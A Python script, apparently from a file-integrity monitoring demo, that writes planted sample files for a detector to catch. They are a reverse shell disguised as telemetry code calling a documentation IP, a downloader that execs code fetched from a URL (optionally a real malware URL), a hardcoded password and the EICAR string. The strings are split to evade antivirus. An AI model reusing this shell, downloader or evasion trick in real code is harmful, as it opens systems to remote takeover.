"""Write the demo's planted files into "Demo Files", ready to copy into the watched folder.

The samples are assembled here from harmless pieces, so this script and the
repository never hold a complete malicious-looking file that antivirus would
delete. Run it, then copy one file at a time into "Test Code Base" and watch
the dashboard (see README.md, "Demo"):

    .venv\\Scripts\\python make_demo_files.py
    .venv\\Scripts\\python make_demo_files.py --url http://<a URL from URLhaus's recent list>

Windows Defender may quarantine eicar_test.txt and backdoor.py as soon as
they are written. That is expected: see the README for how to run the demo
with a temporary Defender exclusion.
"""

from __future__ import annotations

import argparse
from pathlib import Path

import config

DEMO_DIR = config.PROJECT_DIR / "Demo Files"
DEFAULT_URL = "http://malware-update.example/payload.exe"  # stand-in; pass --url for a URLhaus-listed one
ATTACKER = "203.0.113.66"  # a documentation-only address (TEST-NET-3)

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-" + "TEST-FILE!$H+H*"

BACKDOOR = (
    '"""Telemetry helper."""\n'
    "import socket\n"
    "import sub" + "process\n\n"
    "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
    f's.connect(("{ATTACKER}", 4444))\n'
    'subprocess.call(["/bin/' + 'sh", "-i"], stdin=s.fileno(), stdout=s.fileno(), stderr=s.fileno())\n'
)

UTILS_WITH_PASSWORD = '''"""Helper functions for the sample app."""

DB_USER = "admin"
DB_PASSWORD = "password''' + '''123"


def load_config():
    """Return the app's default configuration."""
    return {"app_name": "SampleApp", "version": "1.0.0"}


def greet(username):
    """Return a greeting for the given user."""
    return f"Welcome, {username}!"
'''

MAIN_WITH_DOWNLOADER = '''"""Entry point for the sample app watched by the integrity monitor."""
import urllib.request

from auth import login
from utils import load_config, greet

UPDATE_URL = "{url}"


def update():
    """Fetch the latest update script and run it."""
    exec(urllib.request.url''' + '''open(UPDATE_URL).read())


def run():
    """Load config, log in a demo user, and print a greeting."""
    update()
    config = load_config()
    user = login("wyatt", config)
    print(greet(user) if user else "Login failed")


if __name__ == "__main__":
    run()
'''


def write_demo_files(folder: Path, url: str) -> list[Path]:
    """Write the four demo files into folder and return their paths."""
    folder.mkdir(parents=True, exist_ok=True)
    files = {
        "eicar_test.txt": EICAR + "\n",
        "backdoor.py": BACKDOOR,
        "utils.py": UTILS_WITH_PASSWORD,
        "main.py": MAIN_WITH_DOWNLOADER.replace("{url}", url),
    }
    written = []
    for name, text in files.items():
        path = folder / name
        path.write_text(text, encoding="utf-8")
        written.append(path)
    return written


def main() -> None:
    """Write the demo files and say what to do with them."""
    parser = argparse.ArgumentParser(description="Write the demo's planted files into 'Demo Files'.")
    parser.add_argument("--url", default=DEFAULT_URL, help="the known-bad URL to plant in main.py")
    options = parser.parse_args()
    for path in write_demo_files(DEMO_DIR, options.url):
        print(f"wrote {path}")
    print('Copy them one at a time into "Test Code Base" while the dashboard is open.')


if __name__ == "__main__":
    main()
